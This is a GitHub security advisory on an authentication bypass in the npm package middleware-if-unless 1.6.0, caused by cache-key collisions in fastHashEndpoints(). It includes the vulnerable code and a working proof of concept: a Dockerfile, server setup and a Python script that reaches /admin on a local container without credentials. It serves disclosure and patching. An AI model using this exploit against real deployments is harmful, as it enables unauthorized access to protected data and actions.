---
id: "ghsa-qh3v-q696-68m4"
title: "GHSA-qh3v-q696-68m4: middleware-if-unless: Route Cache Collision Enables Authentication Middleware Bypass"
aliases:
  - "GHSA-qh3v-q696-68m4"
  - "CVE-2026-85710"
order: 79738788
ghsa:
  id: "GHSA-qh3v-q696-68m4"
  severity: "HIGH"
  published: "2026-12-11T17:59:31Z"
  modified: "2026-12-11T17:59:32Z"
  ecosystems:
    - "npm"
  packages:
    - "middleware-if-unless"
  cwes:
    - "CWE-288"
---

# GHSA-qh3v-q696-68m4: middleware-if-unless: Route Cache Collision Enables Authentication Middleware Bypass

| Field | Value |
| --- | --- |
| Advisory | GHSA-qh3v-q696-68m4 |
| Aliases | CVE-2026-85710 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N` |
| Weaknesses | [CWE-288](https://cwe.mitre.org/data/definitions/288.html) |
| Published | 2026-12-11T17:59:31Z |
| Modified | 2026-12-11T17:59:32Z |
| Reviewed by GitHub | 2026-12-11T17:59:31Z |
| Published by NVD | 2026-12-10T19:22:01Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | middleware-if-unless | introduced 1.6.0, fixed 1.6.1; versions 1.6.0 |  |

## Details

##### Summary

The `fastHashEndpoints()` function in `middleware-if-unless` v1.6.0 (`index.js:20–34`) computes router cache keys using only the endpoint array's length, first element, and last element. Two arrays that share the same length, first, and last endpoints but differ in any middle element produce an identical cache key. When a consuming application calls `auth.unless()` twice under the same factory instance with such colliding arrays, the second call retrieves the stale router built for the first call. In the `unless` mode this causes the middleware wrapper to invoke `next()` instead of the protected middleware for routes that should be guarded, achieving a full authentication bypass over the network without any credentials.

##### Details

**Vulnerable function — `index.js:20–34`**

```js
function fastHashEndpoints (endpoints) {
  if (!Array.isArray(endpoints) || endpoints.length === 0) return ''

  let hash = endpoints.length.toString()
  const first = endpoints[0]
  const last = endpoints[endpoints.length - 1]

  hash += '|' + (typeof first === 'string' ? first : (first.url || '') + (first.methods ? first.methods.join(',') : ''))
  hash += '|' + (typeof last === 'string' ? last : (last.url || '') + (last.methods ? last.methods.join(',') : ''))

  return hash
}
```

The function produces the string `"3|/health|/status"` for both `['/health', '/admin', '/status']` and `['/health', '/public', '/status']`, colliding on the middle element.

**Cache lookup and stale router reuse — `index.js:91–92` and `index.js:112`**

```js
const cacheKey = fastHashEndpoints(endpoints)
router = cache.get(cacheKey)          // returns stale router on collision
// ...
cache.set(cacheKey, router)           // overwrites with stale value; second caller never builds its own router
```

**Route evaluation against the wrong router — `index.js:132`**

```js
shouldExecute = router.lookup(req, res)
```

When the cache key collides, `router` was built for the first endpoint array (which listed `/admin` as an exclusion). `router.lookup()` therefore returns a positive match for `GET /admin`, making `shouldExecute = true`.

**Authentication middleware bypass — `index.js:137–141`**

```js
if ((isIff && shouldExecute) || (!isIff && !shouldExecute)) {
  return middleware(req, res, next)
}
return next()     // <- reached for /admin in the second unless() context
```

Because `!isIff` (unless mode) and `!shouldExecute` is `false` (stale match is true), the branch resolves to `next()`, skipping the authentication middleware entirely. An unauthenticated request to `/admin` returns HTTP 200 instead of 401.

**Data flow summary**

| Step | Location | Description |
| --- | --- | --- |
| 1 | `index.js:154–155` | `middleware.unless(options)` forwards route options into `exec()` |
| 2 | `index.js:80` | `endpoints` is taken from caller-supplied options |
| 3 | `index.js:20–33` | `fastHashEndpoints()` computes a collision-prone cache key |
| 4 | `index.js:91–92` | `cache.get(cacheKey)` returns a stale router for the colliding key |
| 5 | `index.js:132` | `router.lookup(req, res)` evaluates `req.url` against the wrong router |
| 6 | `index.js:137–141` | Stale positive match causes `next()` instead of the protected middleware |

##### PoC

**Prerequisites**

- Docker installed on the host.
- The repository cloned with the vulnerable `middleware-if-unless` v1.6.0 source in `repo/` relative to the project root.

**Step 1 — Build the Docker image**

```bash
docker build -f vuln-001/Dockerfile -t vuln001-middleware-if-unless .
```

The `Dockerfile` uses `node:22-slim`, installs production dependencies from the repo, and starts `server.js`, which registers the following colliding unless calls:

```js
// server.js (inside the container)
// Prime cache: hash key = "3|/health|/status"
auth.unless(['/health', '/admin', '/status'])

// Intended policy: only /health, /public, /status excluded from auth.
// Same cache key — stale router (with /admin excluded) is returned.
const guarded = auth.unless(['/health', '/public', '/status'])
```

**Step 2 — Start the container**

```bash
docker run -d --name vuln001-test -p 31337:31337 vuln001-middleware-if-unless
```

**Step 3 — Run the PoC script**

```bash
python3 vuln-001/poc.py
```

The script performs three HTTP GET requests against `http://127.0.0.1:31337`:

1. `GET /public` — should succeed (legitimately excluded); expected HTTP 200.
2. `GET /admin` with `Authorization: Bearer valid-token` — should succeed with credentials; expected HTTP 200.
3. `GET /admin` with **no Authorization header** — **expected HTTP 401, actual HTTP 200**.

**Observed output (dynamic reproduction)**

```
[!!!] VULNERABILITY CONFIRMED
      Expected: 401 Unauthorized
      Actual:   200 OK with body: 'BYPASS: /admin reached without Authorization'
      The stale cached router (primed with /admin in exclusion list)
      caused auth middleware to call next() instead of blocking.

[RESULT] PASS — exploit successful, auth bypass demonstrated
```

**Additional observation**: `GET /public` returned 401, confirming that the stale router (built for the first array) is being used — it does not include `/public` in its exclusion list, so the auth middleware runs and blocks the request.

**Cleanup**

```bash
docker rm -f vuln001-test
```

##### Impact

Any application that:

1. Uses `middleware-if-unless` and calls `iff()` or `unless()` more than once under the same factory instance, **and**
2. Produces at least two endpoint arrays with equal length, identical first element, and identical last element but differing middle elements

is vulnerable to silent authentication or authorization middleware bypass. Unauthenticated network attackers can access protected routes without supplying any credentials. The vulnerability requires no special permissions and no user interaction; it is triggered purely by the library's internal caching behavior, which application developers have no runtime visibility into.

**Confidentiality and Integrity**: Both are rated High because an attacker who bypasses authentication can read sensitive data and perform privileged write operations on protected endpoints.

**Availability**: Not directly affected — the bypass does not degrade service availability.

##### Reproduction artifacts

###### `Dockerfile`

```dockerfile
FROM node:22-slim

WORKDIR /app

# Copy the vulnerable library source
COPY repo/ ./

# Install production and dev dependencies (find-my-way is a runtime dep)
RUN npm install --omit=dev

# Copy the PoC server script
COPY vuln-001/server.js ./server.js

EXPOSE 31337

CMD ["node", "server.js"]
```

###### `poc.py`

```python
#!/usr/bin/env python3
"""
PoC for VULN-001: Route Cache Collision Enables Authentication Middleware Bypass
Package: middleware-if-unless v1.6.0

Root cause: fastHashEndpoints() (index.js:20-34) computes cache keys using only
(array.length, first element, last element). Arrays with equal length, first, and
last elements but different middle elements collide, causing the second unless()
call to receive a stale router from the first call.

Attack scenario:
  1. First call:  auth.unless(['/health', '/admin',  '/status'])  <- primes cache
  2. Second call: auth.unless(['/health', '/public', '/status'])  <- same cache key
     The second call gets the router from step 1, which excludes /admin.
  3. GET /admin with no Authorization header -> 200 instead of 401.
"""

import sys
import time
import urllib.request
import urllib.error

TARGET = "http://127.0.0.1:31337"
TIMEOUT = 5


def request(path, headers=None):
    """Make an HTTP GET request and return (status_code, body)."""
    url = TARGET + path
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def wait_for_server(max_wait=30):
    """Poll until the server is accepting connections."""
    deadline = time.time() + max_wait
    while time.time() < deadline:
        try:
            request("/")
            return True
        except Exception:
            time.sleep(0.3)
    return False


def run():
    print("=" * 60)
    print("VULN-001 PoC: Route Cache Collision Auth Bypass")
    print("Package: middleware-if-unless v1.6.0")
    print("=" * 60)

    # Wait for Node server to be ready
    print("\n[*] Waiting for server at", TARGET)
    if not wait_for_server():
        print("[!] Server did not start in time — aborting")
        sys.exit(2)
    print("[+] Server is up")

    # --- Test 1: Sanity check — /public should be accessible (legitimately excluded) ---
    print("\n[*] Test 1: /public (legitimately excluded from auth)")
    status, body = request("/public")
    print(f"    GET /public -> HTTP {status}")
    print(f"    Body: {body!r}")
    if status == 200 and "legitimately excluded" in body:
        print("    [+] PASS: /public is accessible as expected")
    else:
        print("    [!] Unexpected response for /public")

    # --- Test 2: Sanity check — /admin WITH valid auth should reach the app ---
    print("\n[*] Test 2: /admin with valid Authorization header")
    status, body = request("/admin", headers={"Authorization": "Bearer valid-token"})
    print(f"    GET /admin (with auth) -> HTTP {status}")
    print(f"    Body: {body!r}")
    if status == 200:
        print("    [+] PASS: authenticated request reaches /admin as expected")
    else:
        print("    [!] Unexpected: authenticated /admin returned", status)

    # --- Test 3: Core exploit — /admin WITHOUT auth (should be 401, will be 200) ---
    print("\n[*] Test 3: /admin WITHOUT Authorization header (exploit attempt)")
    status, body = request("/admin")
    print(f"    GET /admin (no auth) -> HTTP {status}")
    print(f"    Body: {body!r}")

    if status == 200 and "BYPASS" in body:
        print("\n[!!!] VULNERABILITY CONFIRMED")
        print("      Expected: 401 Unauthorized")
        print("      Actual:   200 OK with body:", repr(body))
        print("      The stale cached router (primed with /admin in exclusion list)")
        print("      caused auth middleware to call next() instead of blocking.")
        print("\n[RESULT] PASS — exploit successful, auth bypass demonstrated")
        sys.exit(0)
    elif status == 401:
        print("\n[-] Exploit did NOT work — server returned 401 as expected")
        print("    The vulnerability may have been patched or the cache collision")
        print("    did not occur in this environment.")
        print("\n[RESULT] FAIL — no bypass observed")
        sys.exit(1)
    else:
        print("\n[?] Unexpected status:", status, "body:", repr(body))
        print("[RESULT] INCONCLUSIVE")
        sys.exit(2)


if __name__ == "__main__":
    run()
```

## References

- WEB: <https://github.com/BackendStack21/middleware-if-unless/security/advisories/GHSA-qh3v-q696-68m4>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-85710>
- WEB: <https://github.com/BackendStack21/middleware-if-unless/commit/a30e9ac85ff0c30f6b470d20ec6fe4a0d03b9c5c>
- PACKAGE: <https://github.com/BackendStack21/middleware-if-unless>
- WEB: <https://github.com/BackendStack21/middleware-if-unless/releases/tag/v1.6.1>
